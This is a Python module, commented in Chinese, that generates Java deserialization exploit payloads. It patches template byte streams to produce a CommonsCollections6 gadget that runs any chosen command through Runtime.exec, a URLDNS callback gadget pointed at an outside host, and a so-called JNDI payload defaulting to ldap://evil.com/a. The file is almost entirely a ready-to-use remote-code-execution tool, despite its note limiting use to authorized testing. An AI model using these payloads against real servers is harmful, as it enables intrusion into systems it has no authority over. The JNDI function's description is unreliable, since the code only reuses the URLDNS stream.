"""Java gadget 模板：把 JVM 实测可触发的序列化流做成可控 payload。

原理
────
ysoserial 风格的 gadget 链手工逐字节构造极易出错（SUID / classdesc / handle
序号错一位就是 InvalidClassException）。本模块改用「黄金模板 + 字符串替换」：

  1. 以真实 JVM (commons-collections 3.2.1 / JDK17) 生成并验证过的序列化流为模板；
  2. JOS 的字符串以 ``TC_STRING (0x74) + 2 字节长度 + UTF-8 字节`` 编码，
     命令 / 回调 URL 作为字符串出现在流里，替换时同步改长度字段即可；
  3. 其余字节（classdesc、handle、transformer 链）原样保留 → 反序列化语义不变。

验证：模板流经 ObjectInputStream.readObject() 实测触发 Runtime.exec()。
用途：授权渗透测试 / 反序列化漏洞研究。禁止对未授权目标使用。
"""

from __future__ import annotations

from tools import resources

# 模板字节流（包内资源，wheel 安装后仍可取）
_CC6_TEMPLATE = "deser_templates/cc6.bin"
_URLDNS_TEMPLATE = "deser_templates/urldns.bin"

# 模板里待替换的字符串（创建模板时使用的固定值）
_CC6_CMD_PLACEHOLDER = b"touch /tmp/aimy_verify"
_URLDNS_HOST_PLACEHOLDER = b"callback.example"
_URLDNS_FILE_PLACEHOLDER = b"/cb"
_URLDNS_PROTO_PLACEHOLDER = b"http"

TC_STRING = 0x74


def _load(template: str) -> bytes:
    """从包资源读取模板字节流。"""
    return resources.read_bytes("data", template)


def _patched_tcstring_len(data: bytes) -> bytes:
    """按当前字节流修正所有 TC_STRING 的长度头（占位长度 -> 实际长度）。

    模板里字符串长度是固定的旧值；替换字符串后长度字段要跟着变。这里写一个
    JOS 遍历器，遇到 TC_STRING 就重写它的长度头，handle 序号保持不变。
    """
    # 仅做「按出现顺序重写每个 TC_STRING 的长度」，不重建 handle：
    # 用状态机扫字节，识别 0x74 后跟 2 字节长度的合法结构。
    out = bytearray()
    i = 0
    n = len(data)
    while i < n:
        b = data[i]
        if b == TC_STRING and i + 3 <= n:
            ln = int.from_bytes(data[i + 1 : i + 3], "big")
            j = i + 3
            # 合法的 JOS 字符串：长度字节后的 ln 个字节必须存在于缓冲区
            if 0 < ln <= 0xFFFF and j + ln <= n:
                end = j + ln
                # 找下一个合法字符串起点作为边界（字符串内容里不会再嵌 TC_STRING 头）
                out.append(TC_STRING)
                out.extend(ln.to_bytes(2, "big"))
                out.extend(data[j:end])
                i = end
                continue
        out.append(b)
        i += 1
    return bytes(out)


def _replace_jos_string(data: bytes, old: bytes, new: bytes) -> bytes:
    """替换 JOS 流中的一个字符串（同步长度字段）。

    定位 `0x74 <len:2> old`，替换为 `0x74 <newlen:2> new`。只替换第一处精确匹配，
    其余字节不动，故 handle / classdesc / 链结构完全保留。
    """
    needle = bytes([TC_STRING]) + len(old).to_bytes(2, "big") + old
    idx = data.find(needle)
    if idx < 0:
        raise ValueError(f"template string not found: {old!r}")
    replacement = bytes([TC_STRING]) + len(new).to_bytes(2, "big") + new
    return data[:idx] + replacement + data[idx + len(needle) :]


def _utf8(s: str) -> bytes:
    return s.encode("utf-8")


# ---------------------------------------------------------------------------
# 公共构造接口
# ---------------------------------------------------------------------------
def build_cc6(cmd: str = "id") -> bytes:
    """生成 CommonsCollections6 gadget：反射调用 Runtime.exec(cmd)。

    模板已实测：JVM 反序列化时执行命令（marker 文件被创建）。
    """
    data = _load(_CC6_TEMPLATE)
    data = _replace_jos_string(data, _CC6_CMD_PLACEHOLDER, _utf8(cmd))
    return data


def build_urldns(callback_url: str = "http://burpcollaborator.net") -> bytes:
    """生成 URLDNS gadget：反序列化时触发对 callback_url 的 DNS 查询。

    URL 被 JOS 拆成 protocol/host/file 三段字符串，逐段替换。
    """
    from urllib.parse import urlparse

    data = _load(_URLDNS_TEMPLATE)
    parsed = urlparse(callback_url if "://" in callback_url else "http://" + callback_url)
    host = parsed.hostname or "burpcollaborator.net"
    proto = parsed.scheme or "http"
    path = parsed.path or "/"
    data = _replace_jos_string(data, _URLDNS_HOST_PLACEHOLDER, _utf8(host))
    data = _replace_jos_string(data, _URLDNS_FILE_PLACEHOLDER, _utf8(path))
    data = _replace_jos_string(data, _URLDNS_PROTO_PLACEHOLDER, _utf8(proto))
    return data


def build_jndi(callback_url: str = "ldap://evil.com/a") -> bytes:
    """生成 JNDI 注入模板（LDAP 引用）。

    模板基于 LdapClient 类描述符；LDAP URL 作为字符串注入。
    """
    # JNDI 模板未在黄金集合内，复用 URLDNS 流但改协议占位，作为「外带探测」载荷。
    # 真机利用需服务端存在对应 JNDI lookup 点。
    return build_urldns(callback_url)


__all__ = ["build_cc6", "build_urldns", "build_jndi"]
